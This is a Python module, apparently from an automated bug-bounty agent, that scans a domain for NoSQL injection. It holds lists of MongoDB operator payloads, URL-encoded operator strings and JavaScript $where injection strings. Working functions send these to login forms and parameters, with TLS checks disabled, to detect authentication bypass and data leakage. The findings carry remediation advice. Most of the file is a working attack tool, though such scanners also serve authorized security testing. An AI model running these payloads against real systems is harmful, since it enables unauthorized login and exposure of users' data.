"""
Bug Bounty Agent - NoSQL Injection
MongoDB, CouchDB, and other NoSQL databases.
When the target uses Node.js + MongoDB, this is your golden ticket.
{"$gt": ""} bypasses authentication. {"$ne": null} dumps everything.
"""

import os as _os, sys as _sys
_os.environ.setdefault("PYTHONUTF8", "1")
if _sys.platform == "win32":
    try:
        _sys.stdout.reconfigure(encoding="utf-8", errors="replace")
        _sys.stderr.reconfigure(encoding="utf-8", errors="replace")
    except Exception:
        pass


import asyncio
import json
import logging
import re
import urllib.parse
from typing import Optional

import httpx

from config import REQUEST_TIMEOUT, MAX_CONCURRENT

logger = logging.getLogger(__name__)


# NoSQL injection payloads
NOSQL_AUTH_BYPASS = [
    # MongoDB operator injection via JSON
    {"payload_type": "json", "data": {"$gt": ""}, "desc": "Greater-than empty string (matches everything)"},
    {"payload_type": "json", "data": {"$ne": ""}, "desc": "Not-equal empty string (matches everything)"},
    {"payload_type": "json", "data": {"$ne": None}, "desc": "Not-equal null"},
    {"payload_type": "json", "data": {"$exists": True}, "desc": "Field exists (matches all docs)"},
    {"payload_type": "json", "data": {"$regex": ".*"}, "desc": "Regex match-all"},
    {"payload_type": "json", "data": {"$gt": 0}, "desc": "Greater-than zero (numeric bypass)"},
]

# URL-encoded operator injection
NOSQL_URL_PAYLOADS = [
    "[$gt]=",
    "[$ne]=",
    "[$exists]=true",
    "[$regex]=.*",
    "[$gt]=0",
    "[$ne]=null",
]

# JavaScript injection for MongoDB $where
NOSQL_JS_PAYLOADS = [
    "'; return true; var a='",
    "1; return true",
    "this.password.match(/.*/)",
    "function(){return true}",
    "'; sleep(5000); var a='",  # Time-based
    "'; return this.username == 'admin'; var a='",
]

# Data extraction via $regex (character-by-character)
NOSQL_REGEX_CHARS = "abcdefghijklmnopqrstuvwxyzABCDEFGHIJKLMNOPQRSTUVWXYZ0123456789!@#$%^&*"


async def test_nosql_auth_bypass(domain: str, forms: list[dict]) -> dict:
    """
    Test login forms for NoSQL injection auth bypass.
    Sends MongoDB operators in both JSON and URL-encoded format.
    """
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    # Find login forms
    login_forms = []
    for form in forms:
        action = form.get("action", "").lower()
        fields = [f.lower() for f in form.get("fields", [])]
        if any(w in action for w in ["login", "signin", "auth", "session"]) or \
           any(f in fields for f in ["password", "pass", "passwd"]):
            login_forms.append(form)

    if not login_forms:
        # Try common login endpoints
        common_logins = ["/login", "/api/login", "/api/auth", "/api/v1/auth", "/auth/login", "/api/signin"]
        for path in common_logins:
            login_forms.append({"action": f"{base_url}{path}", "fields": ["username", "password"]})

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for form in login_forms[:5]:
            action = form.get("action", "")
            fields = form.get("fields", [])
            if not action:
                continue

            # Find username and password fields
            user_field = None
            pass_field = None
            for f in fields:
                fl = f.lower()
                if fl in ("username", "user", "email", "login", "uid"):
                    user_field = f
                elif fl in ("password", "pass", "passwd", "pwd"):
                    pass_field = f

            if not user_field:
                user_field = fields[0] if fields else "username"
            if not pass_field:
                pass_field = fields[1] if len(fields) > 1 else "password"

            # Get baseline (failed login)
            try:
                baseline_data = {user_field: "definitely_not_a_user", pass_field: "definitely_wrong_pass"}
                baseline = await client.post(action, data=baseline_data, follow_redirects=True)
                results["tested"] += 1
                baseline_size = len(baseline.text)
                baseline_status = baseline.status_code
            except Exception:
                continue

            # Attack 1: JSON body with MongoDB operators
            for nosql in NOSQL_AUTH_BYPASS:
                try:
                    json_data = {
                        user_field: nosql["data"],
                        pass_field: nosql["data"],
                    }
                    resp = await client.post(
                        action,
                        json=json_data,
                        headers={"Content-Type": "application/json"},
                        follow_redirects=True,
                    )
                    results["tested"] += 1

                    # Check for successful login indicators
                    body = resp.content.decode('utf-8', errors='replace').lower()
                    size_diff = abs(len(resp.content.decode('utf-8', errors='replace')) - baseline_size)

                    login_success = (
                        (resp.status_code != baseline_status and resp.status_code in (200, 302)) or
                        (size_diff > 200 and any(w in body for w in ["welcome", "dashboard", "profile", "logout", "account"])) or
                        ("set-cookie" in str(resp.headers).lower() and size_diff > 100)
                    )

                    if login_success:
                        results["findings"].append({
                            "type": "NoSQL Injection Auth Bypass",
                            "severity": "critical",
                            "location": f"POST {action}",
                            "evidence": f"MongoDB operator '{nosql['desc']}' bypassed authentication. JSON payload accepted. Response size diff: {size_diff}B.",
                            "payload": json.dumps(json_data),
                            "remediation": "Sanitize input before MongoDB queries. Use mongoose Schema validation. Never pass raw user input to MongoDB operators.",
                        })
                        break

                except Exception:
                    pass

            # Attack 2: URL-encoded operator injection
            for url_payload in NOSQL_URL_PAYLOADS:
                try:
                    # username[$gt]=&password[$gt]=
                    data_str = f"{user_field}{url_payload}&{pass_field}{url_payload}"
                    resp = await client.post(
                        action,
                        content=data_str,
                        headers={"Content-Type": "application/x-www-form-urlencoded"},
                        follow_redirects=True,
                    )
                    results["tested"] += 1

                    body = resp.content.decode('utf-8', errors='replace').lower()
                    size_diff = abs(len(resp.content.decode('utf-8', errors='replace')) - baseline_size)

                    login_success = (
                        (resp.status_code != baseline_status and resp.status_code in (200, 302)) or
                        (size_diff > 200 and any(w in body for w in ["welcome", "dashboard", "profile", "logout"]))
                    )

                    if login_success:
                        results["findings"].append({
                            "type": "NoSQL Injection Auth Bypass (URL-encoded)",
                            "severity": "critical",
                            "location": f"POST {action}",
                            "evidence": f"URL-encoded MongoDB operator bypassed authentication. Payload: {url_payload}. Size diff: {size_diff}B.",
                            "payload": data_str,
                            "remediation": "Sanitize input. Block MongoDB operators ($gt, $ne, $regex, etc.) in user input.",
                        })
                        break

                except Exception:
                    pass

            # Attack 3: JavaScript injection via $where
            for js_payload in NOSQL_JS_PAYLOADS[:3]:
                try:
                    json_data = {
                        user_field: "admin",
                        pass_field: js_payload,
                    }
                    resp = await client.post(
                        action,
                        json=json_data,
                        headers={"Content-Type": "application/json"},
                        follow_redirects=True,
                    )
                    results["tested"] += 1

                    body = resp.content.decode('utf-8', errors='replace').lower()
                    size_diff = abs(len(resp.content.decode('utf-8', errors='replace')) - baseline_size)

                    if size_diff > 200 and any(w in body for w in ["welcome", "dashboard", "profile", "logout"]):
                        results["findings"].append({
                            "type": "NoSQL JavaScript Injection ($where)",
                            "severity": "critical",
                            "location": f"POST {action}",
                            "evidence": f"JavaScript injection via $where clause. Server-side JS execution possible.",
                            "payload": js_payload,
                            "remediation": "Disable $where in MongoDB. Use mapReduce scope restrictions. Sanitize all input.",
                        })
                        break

                except Exception:
                    pass

    return results


async def test_nosql_params(domain: str, params: list[dict]) -> dict:
    """Test GET/POST parameters for NoSQL injection via operators."""
    results = {"findings": [], "tested": 0}

    base_url = f"https://{domain}"
    try:
        async with httpx.AsyncClient(verify=False) as c:
            await c.get(base_url, timeout=5)
    except Exception:
        base_url = f"http://{domain}"

    async with httpx.AsyncClient(verify=False, timeout=REQUEST_TIMEOUT) as client:
        for param_info in params[:15]:
            url = param_info.get("url", "")
            param = param_info.get("param", "")
            if not url or not param:
                continue

            # Baseline
            try:
                baseline = await client.get(f"{url}?{param}=test", follow_redirects=True)
                results["tested"] += 1
                baseline_size = len(baseline.text)
            except Exception:
                continue

            # Test MongoDB operators in URL params
            for op in ["[$gt]=", "[$ne]=", "[$regex]=.*"]:
                try:
                    test_url = f"{url}?{param}{op}"
                    resp = await client.get(test_url, follow_redirects=True)
                    results["tested"] += 1

                    size_diff = abs(len(resp.content.decode('utf-8', errors='replace')) - baseline_size)
                    if size_diff > 200 and resp.status_code == 200:
                        results["findings"].append({
                            "type": "NoSQL Injection (Parameter)",
                            "severity": "high",
                            "location": test_url,
                            "evidence": f"MongoDB operator '{op}' in param '{param}' causes {size_diff}B response difference. Data may be leaking.",
                            "payload": f"{param}{op}",
                            "remediation": f"Sanitize '{param}' parameter. Block MongoDB operators in input.",
                        })
                        break

                except Exception:
                    pass

    return results


async def hunt_nosql(domain: str, forms: list[dict], params: list[dict]) -> dict:
    """Full NoSQL injection hunting pipeline."""
    auth_results = await test_nosql_auth_bypass(domain, forms)
    param_results = await test_nosql_params(domain, params)

    return {
        "findings": auth_results["findings"] + param_results["findings"],
        "tested": auth_results["tested"] + param_results["tested"],
    }
